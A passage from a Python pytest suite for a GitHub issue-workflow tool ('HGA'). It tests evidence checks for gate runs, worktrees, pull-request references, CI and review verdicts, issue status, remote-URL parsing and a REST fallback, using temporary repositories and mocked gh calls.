    step = ev()["steps"]["5"]
    assert step["ok"] is True and step["facts"][0]["name"] == "gate_passed_on_head" and "T" in step["at"]
    # regression: the last gate exited non-zero
    code = tmp_path / "exit-code"  # outside the repository: the same command, with the result set from here
    flaky = (sys.executable, "-c", "import sys; sys.exit(int(open(sys.argv[1]).read()))", str(code))
    code.write_text("1", encoding="utf-8")
    gate(hga, wt, *flaky)
    assert evidence(hga, 5, "--worktree", str(wt)) == 1
    out = capfd.readouterr().out
    assert "FAILED gate_passed_on_head" in out and "exit 1 on HEAD" in out and ev()["steps"]["5"]["ok"] is False
    # a gate of several commands: each one's latest run counts, so the failed one must pass again
    gate(hga, wt, sys.executable, "-c", "pass")
    assert evidence(hga, 5, "--worktree", str(wt)) == 1
    code.write_text("0", encoding="utf-8")
    gate(hga, wt, *flaky)
    assert evidence(hga, 5, "--worktree", str(wt)) == 0
    # a file changed after the gate (before the commit, HEAD is still the base)
    (wt / "app.py").write_text("x = 2\n", encoding="utf-8")
    assert evidence(hga, 5, "--worktree", str(wt)) == 1
    assert "the files changed since the last one" in capfd.readouterr().out
    gate(hga, wt, sys.executable, "-c", "pass")
    assert evidence(hga, 5, "--worktree", str(wt)) == 0
    # regression: a gate on an older HEAD
    gitrun(wt, "commit", "-q", "-am", "work")
    assert evidence(hga, 5, "--worktree", str(wt)) == 1
    assert "the last one ran on HEAD" in capfd.readouterr().out


def worktree_setup(tmp_path):
    """A main checkout of acme/web-app (origin is a local bare repository, renamed afterwards) and its worktree."""
    origin = tmp_path / "origin.git"
    gitrun(tmp_path, "init", "-q", "--bare", "-b", "main", str(origin))
    main = tmp_path / "web-app"
    gitrun(tmp_path, "clone", "-q", str(origin), str(main))
    gitrun(main, "commit", "-q", "--allow-empty", "-m", "base")
    gitrun(main, "push", "-q", "origin", "main")
    gitrun(main, "remote", "set-head", "origin", "main")
    gitrun(main, "remote", "set-url", "origin", "https://github.com/acme/web-app.git")
    wt = tmp_path / "web-app-18"
    gitrun(main, "worktree", "add", "-q", "-b", "fix/18-x", str(wt), "origin/main")
    gitrun(wt, "branch", "--unset-upstream")
    return main, wt


def facts_of(ev, step):
    return {f["name"]: f["ok"] for f in ev()["steps"][str(step)]["facts"]}


def test_evidence_step3_worktree(hga, ev, gitenv, tmp_path, capsys):
    main, wt = worktree_setup(tmp_path)
    assert evidence(hga, 3, "--worktree", str(wt)) == 0
    assert facts_of(ev, 3) == {"is_worktree": True, "branch_exists": True, "base_on_default": True, "no_upstream": True}
    assert "base " in capsys.readouterr().out
    # the main checkout is not a worktree
    assert evidence(hga, 3, "--worktree", str(main)) == 1
    assert facts_of(ev, 3)["is_worktree"] is False
    # an upstream set (a plain push would go there)
    gitrun(wt, "branch", "--set-upstream-to", "origin/main")
    assert evidence(hga, 3, "--worktree", str(wt)) == 1
    assert facts_of(ev, 3) == {"is_worktree": True, "branch_exists": True, "base_on_default": True, "no_upstream": False}
    # a branch started from a local commit that origin's default branch does not have
    gitrun(main, "commit", "-q", "--allow-empty", "-m", "local only")
    other = tmp_path / "web-app-19"
    gitrun(main, "worktree", "add", "-q", "-b", "fix/19-y", str(other), "main")
    assert evidence(hga, 3, "--worktree", str(other)) == 1
    assert facts_of(ev, 3)["base_on_default"] is False
    # another repository's worktree
    assert hga.main(["evidence", "acme/api", "18", "--step", "3", "--worktree", str(wt)]) == 1


def fake_gh(hga, monkeypatch, view, runs="", statuses="", files="61\tapp.py\n", pr_labels=(), labels=(), follow_up=None):
    def gh(*args):
        if args[:2] == ("pr", "view"):
            return json.dumps(list(pr_labels)) if "labels" in args else json.dumps(view)
        if args[:2] == ("repo", "view"):
            return "main\n"
        if args[:2] == ("issue", "view"):
            return json.dumps(follow_up) if "state,body" in args else json.dumps(list(labels))
        path = next(x for x in args if x.startswith("repos/"))
        if path.endswith("/check-runs"):
            return runs
        if path.endswith("/status"):
            return statuses
        if path.endswith("/files"):
            return files
        raise AssertionError(args)
    monkeypatch.setattr(hga, "gh", gh)


def closes(*nums, repo=("acme", "web-app")):
    return [{"number": n, "repository": {"name": repo[1], "owner": {"login": repo[0]}}} for n in nums]


def pr(head, refs=None, state="OPEN", base="main", body="Closes #18"):
    return {"number": 7, "state": state, "headRefOid": head, "baseRefName": base, "body": body,
            "closingIssuesReferences": closes(18) if refs is None else refs}


def test_evidence_step7_pr(hga, ev, gitenv, tmp_path, monkeypatch, capsys):
    wt = plain_repo(tmp_path)
    head = head_of(wt)
    fake_gh(hga, monkeypatch, pr(head))
    assert evidence(hga, 7, "--worktree", str(wt), "--pr", "7") == 0
    rec = ev()["steps"]["7"]
    assert rec["ok"] and rec["head"] == head and rec["pr"] == 7
    assert facts_of(ev, 7) == {"pr_open": True, "pr_head_matches": True, "pr_references_issue": True}
    # regression: the PR's head differs from the worktree's HEAD
    fake_gh(hga, monkeypatch, pr("f" * 40))
    assert evidence(hga, 7, "--worktree", str(wt), "--pr", "7") == 1
    assert "FAILED pr_head_matches · PR head fffffff" in capsys.readouterr().out
    # regression: the PR does not reference the issue (only another one, or one in another repository)
    fake_gh(hga, monkeypatch, pr(head, closes(17) + closes(18, repo=("acme", "api"))))
    assert evidence(hga, 7, "--worktree", str(wt), "--pr", "7") == 1
    assert "FAILED pr_references_issue · closingIssuesReferences: #17" in capsys.readouterr().out
    fake_gh(hga, monkeypatch, pr(head, state="MERGED"))
    assert evidence(hga, 7, "--worktree", str(wt), "--pr", "7") == 1
    assert facts_of(ev, 7)["pr_open"] is False


def test_evidence_step7_with_the_closing_label_the_pr_closes_nothing(hga, ev, gitenv, tmp_path, monkeypatch):
    write(tmp_path / "kb" / "hga.config.json", {"labels": {"closing": "done"}})
    wt = plain_repo(tmp_path)
    fake_gh(hga, monkeypatch, pr(head_of(wt)))
    assert evidence(hga, 7, "--worktree", str(wt), "--pr", "7") == 1
    assert facts_of(ev, 7)["pr_references_issue"] is False
    fake_gh(hga, monkeypatch, pr(head_of(wt), [], body="Closes nothing"))
    assert evidence(hga, 7, "--worktree", str(wt), "--pr", "7") == 1
    fake_gh(hga, monkeypatch, pr(head_of(wt), [], body="Ref #18"))
    assert evidence(hga, 7, "--worktree", str(wt), "--pr", "7") == 0


def test_evidence_step7_ref_cases_of_the_skill(hga, ev, gitenv, tmp_path, monkeypatch, capsys):
    """Step 7.1's `Ref #n` PRs: one into another base (GitHub's closing keyword does not work there), and a
    deliberately partial one."""
    wt = plain_repo(tmp_path)
    fake_gh(hga, monkeypatch, pr(head_of(wt), [], base="release/1.x", body="Ref #18 — the 1.x backport"))
    assert evidence(hga, 7, "--worktree", str(wt), "--pr", "7") == 0
    assert "base release/1.x, not the default branch: the description says `Ref #18`" in capsys.readouterr().out
    fake_gh(hga, monkeypatch, pr(head_of(wt), [], base="release/1.x", body="Ref #180"))
    assert evidence(hga, 7, "--worktree", str(wt), "--pr", "7") == 1
    # partial: Ref #n and not closing it
    fake_gh(hga, monkeypatch, pr(head_of(wt), [], body="Ref #18; the export is left for #19"))
    assert evidence(hga, 7, "--worktree", str(wt), "--pr", "7") == 1
    assert evidence(hga, 7, "--worktree", str(wt), "--pr", "7", "--partial") == 0
    assert ev()["steps"]["7"]["partial"] is True
    fake_gh(hga, monkeypatch, pr(head_of(wt), [], body="**Ref:** #18 · the rest in #19"))
    assert evidence(hga, 7, "--worktree", str(wt), "--pr", "7", "--partial") == 0
    fake_gh(hga, monkeypatch, pr(head_of(wt), [], body="Prefs #18"))
    assert evidence(hga, 7, "--worktree", str(wt), "--pr", "7", "--partial") == 1
    fake_gh(hga, monkeypatch, pr(head_of(wt), body="Closes #18, Ref #18"))
    assert evidence(hga, 7, "--worktree", str(wt), "--pr", "7", "--partial") == 1


A = "a" * 40
B = "b" * 40


def test_evidence_step8_review_local_provider(hga, ev, monkeypatch, capsys):
    hga.save_evidence("acme/web-app", 18, {**hga.load_evidence("acme/web-app", 18),
                                           "steps": {"7": {"ok": True, "at": "x", "facts": [], "pr": 7, "head": A}}})
    ok_runs = "lint\tcompleted\tsuccess\ndocs\tcompleted\tskipped\n"
    fake_gh(hga, monkeypatch, pr(A), runs=ok_runs, statuses="ci/legacy\tsuccess\n")
    done_on(hga, A)
    assert evidence(hga, 8, "--pr", "7") == 0
    assert facts_of(ev, 8) == {"head_unchanged": True, "ci_finished": True, "done_review": True,
                               "bot_review_clean": True}
    assert "3 check(s) passed" in capsys.readouterr().out
    fake_gh(hga, monkeypatch, pr(A), runs="lint\tcompleted\tneutral\n")
    assert evidence(hga, 8, "--pr", "7") == 0
    fake_gh(hga, monkeypatch, pr(A), runs="lint\tin_progress\t\ntest\tcompleted\tfailure\n")
    assert evidence(hga, 8, "--pr", "7") == 1
    assert "FAILED ci_finished · failed: test (failure); pending: lint" in capsys.readouterr().out
    fake_gh(hga, monkeypatch, pr(A), statuses="ci/legacy\tpending\n")
    assert evidence(hga, 8, "--pr", "7") == 1
    # no CI at all: nothing to wait for — allowed, but said as "no CI", not as a pass
    fake_gh(hga, monkeypatch, pr(A))
    assert evidence(hga, 8, "--pr", "7") == 0
    out = capsys.readouterr().out
    assert "ok     ci_finished · no CI: no check run or commit status on" in out and "passed on" not in out
    # a review fix pushed after step 7's record
    fake_gh(hga, monkeypatch, pr(B), runs=ok_runs)
    assert evidence(hga, 8, "--pr", "7") == 1
    assert "changed since the step-7 record (aaaaaaa)" in capsys.readouterr().out


def test_evidence_step8_bot_provider_needs_a_clean_review_of_the_head(hga, ev, tmp_path, monkeypatch, capsys):
    write(tmp_path / "kb" / "hga.config.json", {"review": {"provider": "copilot"}})
    hga.save_evidence("acme/web-app", 18, {**hga.load_evidence("acme/web-app", 18),
                                           "steps": {"7": {"ok": True, "at": "x", "facts": [], "pr": 7, "head": A}}})
    done_on(hga, A)
    fake_gh(hga, monkeypatch, pr(A), files="61\tapp.py\n")
    assert evidence(hga, 8, "--pr", "7") == 1
    assert "FAILED bot_review_clean · standard class: no clean copilot review of aaaaaaa" in capsys.readouterr().out
    # a small standard change takes the quick track: no bot round; the tests don't make it bigger
    fake_gh(hga, monkeypatch, pr(A), files="60\tapp.py\n300\ttests/test_app.py\n")
    assert evidence(hga, 8, "--pr", "7") == 0
    assert "ok     bot_review_clean · quick track (standard, small: 1 file(s), 60 line(s)): no copilot round" \
        in capsys.readouterr().out
    # a low class has no bot round
    fake_gh(hga, monkeypatch, pr(A), files="1\tREADME.md\n")
    assert evidence(hga, 8, "--pr", "7") == 0
    # the issue's high label makes it high
    fake_gh(hga, monkeypatch, pr(A), files="1\tREADME.md\n", labels=["risk:high"])
    assert evidence(hga, 8, "--pr", "7") == 1
    # review-wait's clean result for the head, then a fix (new head B) reviewed clean too
    data = hga.load_evidence("acme/web-app", 18)
    data["reviews"] += [{"provider": "copilot", "head": A, "result": "clean", "at": "x"},
                        {"provider": "copilot", "head": B, "result": "clean", "at": "y"}]
    hga.save_evidence("acme/web-app", 18, data)
    done_on(hga, B)
    fake_gh(hga, monkeypatch, pr(B), files="61\tapp.py\n")
    assert evidence(hga, 8, "--pr", "7") == 0
    assert "head_unchanged · PR head bbbbbbb = the latest review" in capsys.readouterr().out


def test_evidence_step8_review_closed_by_the_maintainer(hga, ev, tmp_path, monkeypatch, capsys):
    """Step 8, point 5: the maintainer closed the bot review; the follow-up issue stands for the clean review."""
    write(tmp_path / "kb" / "hga.config.json", {"review": {"provider": "codex"}})
    hga.save_evidence("acme/web-app", 18, {**hga.load_evidence("acme/web-app", 18),
                                           "steps": {"7": {"ok": True, "at": "x", "facts": [], "pr": 7, "head": A}}})
    fake_gh(hga, monkeypatch, pr(A), follow_up={"state": "OPEN", "body": "**Ref:** #18 / PR #7"})
    done_on(hga, A)
    assert evidence(hga, 8, "--pr", "7") == 1
    assert evidence(hga, 8, "--pr", "7", "--closed-with", "21") == 0
    assert "ok     bot_review_closed · follow-up #21 is OPEN and names PR #7" in capsys.readouterr().out
    assert ev()["steps"]["8"]["closed_with"] == 21
    fake_gh(hga, monkeypatch, pr(A), follow_up={"state": "OPEN", "body": "Ref: PR #70"})
    assert evidence(hga, 8, "--pr", "7", "--closed-with", "21") == 1
    fake_gh(hga, monkeypatch, pr(A), follow_up={"state": "CLOSED", "body": "https://github.com/acme/web-app/pull/7"})
    assert evidence(hga, 8, "--pr", "7", "--closed-with", "21") == 1


def done_on(hga, head, repo="acme/web-app", num=18, verdict="DONE", accepted=False, pr_num=7):
    """A recorded done review (#141) of the head, as `HGA done-review` writes it."""
    data = hga.load_evidence(repo, num)
    data["done_review"] = {"verdict": verdict, "head": head, "pr": pr_num, "unchecked": [], "rounds": 1,
                           "accepted_by_maintainer": accepted, "run": hga.current_run(repo, num), "at": "x"}
    hga.save_evidence(repo, num, data)


def answer(tmp_path, text):
    f = tmp_path / "done-review.md"
    f.write_text(text, encoding="utf-8")
    return str(f)


def done_review(hga, tmp_path, text, *extra, head=A):
    return hga.main(["done-review", "acme/web-app", "18", "--pr", "7", "--head", head[:7],
                     "--file", answer(tmp_path, text), *extra])


def test_done_review_records_the_verdict_the_head_and_the_unchecked_criteria(hga, ev, tmp_path, monkeypatch, capsys):
    fake_gh(hga, monkeypatch, pr(A))
    text = ("C1 · met · SKILL.md step 8 point 7; the old branch was not checked before\nC2 · not checked · needs a browser\n"
            "- C3: NOT CHECKED — no CI access\n| C4 | not checked | needs a person |\n\n**VERDICT: DONE**\n\n")
    assert done_review(hga, tmp_path, text) == 0
    rec = ev()["done_review"]
    assert (rec["verdict"], rec["head"], rec["pr"], rec["unchecked"], rec["rounds"]) == ("DONE", A, 7, ["C2", "C3", "C4"], 1)
    assert rec["accepted_by_maintainer"] is False and rec["at"]
    assert "Done review: DONE · aaaaaaa · round 1 · not checked: C2, C3, C4" in capsys.readouterr().out
    # the same head recorded again (a retry) is the same round; a new head's review counts up
    assert done_review(hga, tmp_path, text) == 0
    assert ev()["done_review"]["rounds"] == 1
    fake_gh(hga, monkeypatch, pr(B))
    assert done_review(hga, tmp_path, "C1 · met · x\nverdict:   done", head=B) == 0
    assert ev()["done_review"]["rounds"] == 2


@pytest.mark.parametrize("last", ["VERDICT: NOT DONE", "`VERDICT: NOT DONE`", "VERDICT: DONE, mostly",
                                  "VERDICT: DONE?", "Looks done to me.", ""])
def test_done_review_anything_but_a_clean_done_line_is_not_done(hga, ev, tmp_path, monkeypatch, capsys, last):
    fake_gh(hga, monkeypatch, pr(A))
    assert done_review(hga, tmp_path, f"C1 · gap · the subcommand is missing\n{last}\n") == 1
    assert ev()["done_review"]["verdict"] == "NOT DONE"
    out = capsys.readouterr().out
    assert "Done review: NOT DONE" in out
    if "VERDICT: NOT DONE" not in last:
        assert "malformed" in out


def test_evidence_step8_needs_a_done_review_of_the_current_head(hga, ev, monkeypatch, capsys):
    hga.save_evidence("acme/web-app", 18, {**hga.load_evidence("acme/web-app", 18),
                                           "steps": {"7": {"ok": True, "at": "x", "facts": [], "pr": 7, "head": A}}})
    fake_gh(hga, monkeypatch, pr(A), runs="lint\tcompleted\tsuccess\n")
    assert evidence(hga, 8, "--pr", "7") == 1
    assert "FAILED done_review · no done review recorded: run HGA done-review" in capsys.readouterr().out
    done_on(hga, A, verdict="NOT DONE")
    assert evidence(hga, 8, "--pr", "7") == 1
    assert "FAILED done_review · NOT DONE on aaaaaaa" in capsys.readouterr().out
    done_on(hga, A, verdict="NOT DONE", accepted=True)
    assert evidence(hga, 8, "--pr", "7") == 0
    assert "ok     done_review · NOT DONE on aaaaaaa, accepted by the maintainer" in capsys.readouterr().out
    done_on(hga, A)
    assert evidence(hga, 8, "--pr", "7") == 0
    assert "ok     done_review · DONE on aaaaaaa" in capsys.readouterr().out
    # a fix pushed after the done review: the verdict is for the old head
    data = hga.load_evidence("acme/web-app", 18)
    data["steps"]["7"]["head"] = B
    hga.save_evidence("acme/web-app", 18, data)
    fake_gh(hga, monkeypatch, pr(B), runs="lint\tcompleted\tsuccess\n")
    assert evidence(hga, 8, "--pr", "7") == 1
    assert ("FAILED done_review · the done review is for aaaaaaa, the head is bbbbbbb"
            in capsys.readouterr().out)


def test_done_review_accepted_by_the_maintainer_is_recorded(hga, ev, tmp_path, monkeypatch, capsys):
    fake_gh(hga, monkeypatch, pr(A))
    text = "C4 · gap · no live run\nVERDICT: NOT DONE"
    assert done_review(hga, tmp_path, text) == 1
    # low class: a fix round (head B) and no second review — the maintainer accepts the recorded verdict for the
    # fixed head: no new review, so no new round, and the acceptance names the head it covers
    fake_gh(hga, monkeypatch, pr(B), runs="lint\tcompleted\tsuccess\n")
    assert done_review(hga, tmp_path, text, "--accepted-by-maintainer", head=A) == 0
    rec = ev()["done_review"]
    assert (rec["head"], rec["accepted_head"], rec["rounds"]) == (A, B, 1)
    data = hga.load_evidence("acme/web-app", 18)
    data["steps"]["7"] = {"ok": True, "at": "x", "facts": [], "pr": 7, "head": B}
    hga.save_evidence("acme/web-app", 18, data)
    capsys.readouterr()
    assert evidence(hga, 8, "--pr", "7") == 0
    assert "ok     done_review · NOT DONE on bbbbbbb (reviewed on aaaaaaa), accepted by the maintainer" \
        in capsys.readouterr().out


def test_done_review_refuses_a_head_the_reviewer_did_not_see_and_a_closed_pr(hga, ev, tmp_path, monkeypatch, capsys):
    fake_gh(hga, monkeypatch, pr(B))
    assert done_review(hga, tmp_path, "C1 · met · x\nVERDICT: DONE", head=A) == 5
    assert "the reviewer saw aaaaaaa, the PR's head is bbbbbbb: nothing recorded" in capsys.readouterr().err
    assert not hga.evidence_file("acme/web-app", 18).exists()  # nothing recorded
    fake_gh(hga, monkeypatch, pr(A, state="MERGED"))
    assert done_review(hga, tmp_path, "C1 · met · x\nVERDICT: DONE") == 4
    assert "PR #7 is MERGED" in capsys.readouterr().err

    def broken(*args):
        raise RuntimeError("gh: authentication required")
    monkeypatch.setattr(hga, "gh", broken)
    monkeypatch.setattr(hga, "rest", broken)
    assert done_review(hga, tmp_path, "C1 · met · x\nVERDICT: DONE") == 4
    assert "cannot read PR #7" in capsys.readouterr().err


def test_done_review_rounds_count_within_one_run_and_pr(hga, ev, tmp_path, monkeypatch):
    fake_gh(hga, monkeypatch, pr(A))
    state = hga.state_file("acme/web-app", 18)
    state.parent.mkdir(parents=True, exist_ok=True)
    state.write_text(json.dumps({"startedAt": 1000}), encoding="utf-8")
    assert done_review(hga, tmp_path, "VERDICT: NOT DONE") == 1
    fake_gh(hga, monkeypatch, pr(B))
    assert done_review(hga, tmp_path, "VERDICT: DONE", head=B) == 0
    assert ev()["done_review"]["rounds"] == 2 and hga.done_review_rounds("acme/web-app", 18, 1000) == 2
    # a new run of the same issue starts at 1; the old run's count is not this run's
    state.write_text(json.dumps({"startedAt": 2000}), encoding="utf-8")
    assert hga.done_review_rounds("acme/web-app", 18, 2000) is None
    assert done_review(hga, tmp_path, "VERDICT: DONE", head=B) == 0
    assert ev()["done_review"]["rounds"] == 1


def test_evidence_step8_done_review_of_another_pr_does_not_count(hga, ev, monkeypatch, capsys):
    hga.save_evidence("acme/web-app", 18, {**hga.load_evidence("acme/web-app", 18),
                                           "steps": {"7": {"ok": True, "at": "x", "facts": [], "pr": 7, "head": A}}})
    data = hga.load_evidence("acme/web-app", 18)
    data["done_review"] = {"verdict": "DONE", "head": A, "pr": 6, "rounds": 1}
    hga.save_evidence("acme/web-app", 18, data)
    fake_gh(hga, monkeypatch, pr(A), runs="lint\tcompleted\tsuccess\n")
    assert evidence(hga, 8, "--pr", "7") == 1
    assert "FAILED done_review · the done review is for PR #6, not #7" in capsys.readouterr().out


def test_done_review_rounds_reach_the_metrics_record_and_old_records_read_empty(hga, ev, tmp_path, capsys):
    rec = a_record()
    assert "done_review_rounds" not in rec  # an older record
    rows = hga.metrics_rows(rec, "a/b/1-x", False, set())
    assert rows[0]["done_review_rounds"] is None and "done_review_rounds" in hga.METRICS_COLUMNS
    rows = hga.metrics_rows({**rec, "done_review_rounds": 2}, "a/b/1-x", False, set())
    assert rows[0]["done_review_rounds"] == 2
    data = hga.load_evidence("acme/web-app", 7)
    assert hga.done_review_rounds("acme/web-app", 7) is None
    data["done_review"] = {"verdict": "DONE", "head": A, "rounds": 3, "run": 1000}
    hga.save_evidence("acme/web-app", 7, data)
    assert hga.done_review_rounds("acme/web-app", 7, 1000) == 3
    assert hga.done_review_rounds("acme/web-app", 7) is None  # a run nobody can name takes no rounds


def test_evidence_step9_reads_back_the_configured_status(hga, ev, tmp_path, monkeypatch, capsys):
    issue = {"state": "OPEN", "labels": {"nodes": [{"name": "in-review"}]}, "projectItems": {"nodes": []}}
    monkeypatch.setattr(hga, "issue_items", lambda repo, num: issue)
    assert evidence(hga, 9) == 0
    assert facts_of(ev, 9) == {"status_read_back": True, "issue_open": True}
    issue["labels"]["nodes"] = [{"name": "in-progress"}]
    assert evidence(hga, 9) == 1
    assert "FAILED status_read_back · labels: Status In Progress, step 9 sets In Review" in capsys.readouterr().out
    issue.update(state="CLOSED", labels={"nodes": [{"name": "in-review"}]})
    assert evidence(hga, 9) == 1
    assert facts_of(ev, 9)["issue_open"] is False
    # regression: a board whose step-9 option is configured differently from what reads back
    write(tmp_path / "kb" / "hga.config.json", {"github": {"project": "Eng", "statuses": {"in_review": "Waiting"}}})
    hga.CFG = {}
    item = {"project": {"title": "Eng"}, "fieldValueByName": {"name": "Done"}}
    issue.update(state="OPEN", projectItems={"nodes": [item]})
    assert evidence(hga, 9) == 1
    assert "FAILED status_read_back · Eng: Status Done, step 9 sets Waiting" in capsys.readouterr().out
    item["fieldValueByName"] = {"name": "waiting"}
    assert evidence(hga, 9) == 0


def test_evidence_failed_read_overwrites_an_earlier_ok(hga, ev, monkeypatch, capsys):
    monkeypatch.setattr(hga, "issue_items", lambda repo, num: {"state": "OPEN", "labels": {"nodes": [{"name": "in-review"}]}})
    assert evidence(hga, 9) == 0

    def broken(repo, num):
        raise RuntimeError("gh api graphql…: HTTP 502")
    monkeypatch.setattr(hga, "issue_items", broken)
    assert evidence(hga, 9) == 1
    assert ev()["steps"]["9"]["ok"] is False
    assert "FAILED read · gh api graphql…: HTTP 502" in capsys.readouterr().out


def test_review_wait_clean_result_records_the_head(hga, ev, monkeypatch, capsys):
    view = {"headRefOid": HEAD, "closingIssuesReferences": closes(18)}

    def gh(*args):
        if args[:2] == ("pr", "view"):
            return json.dumps(view)
        if args[1].endswith("/reviews"):
            return json.dumps([review("COMMENTED")])
        return "[]"
    monkeypatch.setattr(hga, "gh", gh)
    monkeypatch.setattr(hga.time, "sleep", lambda s: None)
    # without --issue: the issues the PR closes
    assert hga.main(["review-wait", "acme/web-app", "7", "--provider", "copilot", "--interval", "0"]) == 0
    entry = ev()["reviews"][-1]
    assert (entry["provider"], entry["head"], entry["result"]) == ("copilot", HEAD, "clean") and entry["at"]
    assert "Recorded: the clean copilot review of abc1234" in capsys.readouterr().out
    # with --issue, for that issue
    assert hga.main(["review-wait", "acme/web-app", "7", "--provider", "copilot", "--interval", "0", "--issue", "20"]) == 0
    assert json.loads(hga.evidence_file("acme/web-app", 20).read_text())["reviews"][0]["head"] == HEAD
    # findings: no entry
    view["closingIssuesReferences"] = []
    assert hga.main(["review-wait", "acme/web-app", "7", "--provider", "copilot", "--interval", "0"]) == 0
    assert "pass --issue" in capsys.readouterr().err
    assert len(ev()["reviews"]) == 1


def test_evidence_record_is_next_to_the_state_file(hga, ev, tmp_path):
    assert hga.evidence_file("acme/web-app", 18) == tmp_path / "issue" / "acme-web-app-18.evidence.json"
    assert hga.state_file("acme/web-app", 18) == tmp_path / "issue" / "acme-web-app-18.json"


def test_evidence_digest_matches_the_pane(hga):
    # the same vector as the pane test ('the digest is the one HGA evidence writes')
    e = {"ok": True, "at": "2026-10-22T10:00:00.000+02:00",
         "facts": [{"name": "pr_open", "ok": True, "detail": "PR #7 is OPEN · ő \"q\"\n"}], "pr": 7, "head": "abc"}
    assert hga.evidence_digest("acme/web-app#18", 7, e) == "fnv1a32:edb2961e"
    assert hga.evidence_digest("acme/web-app#18", 3, e) == "fnv1a32:eda99bc2"
    assert hga.evidence_digest("acme/web-app#18", 7, {**e, "digest": "ignored"}) == "fnv1a32:edb2961e"


def test_evidence_writes_the_entry_digest(hga, ev, monkeypatch):
    monkeypatch.setattr(hga, "issue_items", lambda repo, num: {"state": "OPEN", "labels": {"nodes": [{"name": "in-review"}]}})
    assert evidence(hga, 9) == 0
    entry = ev()["steps"]["9"]
    assert entry["digest"] == hga.evidence_digest("acme/web-app#18", 9, entry)


# --- GitHub remote URLs (repo-check, origin_repo, worktree facts) --------------------------------

@pytest.mark.parametrize("url", [
    "https://github.com/hgahub/duumbi-app.git",
    "https://github.com/hgahub/duumbi-app",
    "git@github.com:hgahub/duumbi-app.git",
    "ssh://git@github.com/hgahub/duumbi-app.git",
    "git@github.com-hgahub:hgahub/duumbi-app.git",  # SSH host alias, ~/.ssh/config `Host github.com-hgahub`
    "ssh://git@github.com-work/hgahub/duumbi-app",
])
def test_github_repo_recognizes_github_remotes(hga, monkeypatch, url):
    monkeypatch.setattr(hga, "ssh_hostname", lambda alias: pytest.fail(f"ssh -G must not run for {url}"))
    assert hga.github_repo(url) == "hgahub/duumbi-app"


def test_github_repo_resolves_other_ssh_aliases(hga, monkeypatch):
    hosts = {"gh-work": "github.com", "gitlab-work": "gitlab.com"}
    monkeypatch.setattr(hga, "ssh_hostname", hosts.get)
    assert hga.github_repo("git@gh-work:acme/web-app.git") == "acme/web-app"
    assert hga.github_repo("ssh://git@gh-work:2222/acme/web-app.git") == "acme/web-app"
    assert hga.github_repo("git@gitlab-work:acme/web-app.git") is None
    assert hga.github_repo("git@unknown:acme/web-app.git") is None


@pytest.mark.parametrize("url", ["", "https://gitlab.com/acme/web-app.git", "/srv/git/web-app.git"])
def test_github_repo_rejects_other_remotes(hga, monkeypatch, url):
    monkeypatch.setattr(hga, "ssh_hostname", lambda alias: None)
    assert hga.github_repo(url) is None


def test_ssh_hostname_reads_ssh_g(hga, monkeypatch):
    out = "user git\nhostname github.com\nport 22\n"
    monkeypatch.setattr(hga.subprocess, "run",
                        lambda cmd, **kw: subprocess.CompletedProcess(cmd, 0, stdout=out, stderr=""))
    assert hga.ssh_hostname("github.com-hgahub") == "github.com"


def test_repo_check_accepts_an_ssh_host_alias(hga, tmp_path, capsys):
    repo = tmp_path / "duumbi-app"
    subprocess.run(["git", "init", "-q", str(repo)], check=True)
    subprocess.run(["git", "-C", str(repo), "remote", "add", "origin",
                    "git@github.com-hgahub:hgahub/duumbi-app.git"], check=True)
    assert hga.main(["repo-check", "hgahub/duumbi-app", "--path", str(repo)]) == 0
    assert "OK:" in capsys.readouterr().out


# --- REST fallback: GraphQL refused (a Claude Code cloud session) ---------------------------------

REFUSED = "HTTP 403: GitHub GraphQL is not available from Claude Code sessions; use the REST API"


def rest_issue_row(n, labels=(), state="open", reason=None, pr=False, blocked_by=0, title=None):
    row = {"number": n, "node_id": f"I_{n}", "title": title or f"t{n}", "state": state, "state_reason": reason,
           "labels": [{"name": x} for x in labels], "assignees": [], "type": None,
           "issue_dependencies_summary": {"blocked_by": blocked_by, "total_blocked_by": blocked_by}}
    if pr:
        row["pull_request"] = {"url": "u"}
    return row


class FakeRest:
    """GitHub as a cloud session sees it: GraphQL and the gh commands built on it refused, REST answering."""

    def __init__(self, hga, monkeypatch, issues=(), repo_labels=(), owner_type="User", deps=None, pulls=None):
        self.issues = {i["number"]: i for i in issues}
        self.repo_labels = set(repo_labels)
        self.owner_type, self.deps, self.pulls = owner_type, deps or {}, pulls or {}
        self.calls, self.gql_calls = [], 0
        self.requested, self.accepts_reviewers = [], ["Copilot"]
        monkeypatch.setattr(hga, "gh", self.gh)
        monkeypatch.setattr(hga, "gql", self.gql)

    def gql(self, q, **v):
        self.gql_calls += 1
        raise RuntimeError(f"gh api graphql -f…: {REFUSED}")

    def gh(self, *args):
        self.calls.append(args)
        if args[0] != "api" or args[1] == "graphql":
            raise RuntimeError(f"gh {' '.join(args[:3])}…: {REFUSED}")
        method, rest = "GET", list(args[1:])
        if rest[0] == "-X":
            method, rest = rest[1], rest[2:]
        path, fields = rest[0], [x for x in rest[1:] if x != "-f"]
        base = path.split("?")[0]
        page = int(re.search(r"[?&]page=(\d+)", path).group(1)) if re.search(r"[?&]page=", path) else 1
        m = re.fullmatch(r"repos/[^/]+/[^/]+(/.*)?", base)
        tail = m.group(1) or ""
        if tail == "" and method == "GET":
            return json.dumps({"owner": {"type": self.owner_type}, "default_branch": "main"})
        if tail == "/labels":
            if method == "POST":
                self.repo_labels.add(next(f.split("=", 1)[1] for f in fields if f.startswith("name=")))
                return "{}"
            return json.dumps([{"name": x} for x in sorted(self.repo_labels)] if page == 1 else [])
        if tail == "/issues":
            rows = [i for i in self.issues.values() if i["state"] == "open"]
            return json.dumps(rows if page == 1 else [])
        mi = re.fullmatch(r"/issues/(\d+)(/.*)?", tail)
        if mi:
            n, sub = int(mi.group(1)), mi.group(2) or ""
            if n not in self.issues:
                raise RuntimeError(f"gh api {path}…: HTTP 404: Not Found")
            i = self.issues[n]
            if sub == "" and method == "PATCH":
                i["type"] = {"name": next(f.split("=", 1)[1] for f in fields if f.startswith("type="))}
                return json.dumps(i)
            if sub == "":
                return json.dumps(i)
            if sub == "/labels" and method == "POST":
                for f in fields:
                    name = f.split("=", 1)[1]
                    if name not in {x["name"] for x in i["labels"]}:
                        i["labels"].append({"name": name})
                return "[]"
            if sub == "/labels":
                return json.dumps(i["labels"])
            if sub.startswith("/labels/") and method == "DELETE":
                gone = hga_unquote(sub[len("/labels/"):])
                i["labels"] = [x for x in i["labels"] if x["name"] != gone]
                return "[]"
            if sub.startswith("/dependencies/"):
                kind = sub.rsplit("/", 1)[1]
                rows = [self.issues[b] for b in self.deps.get(n, {}).get(kind, [])]
                return json.dumps(rows if page == 1 else [])
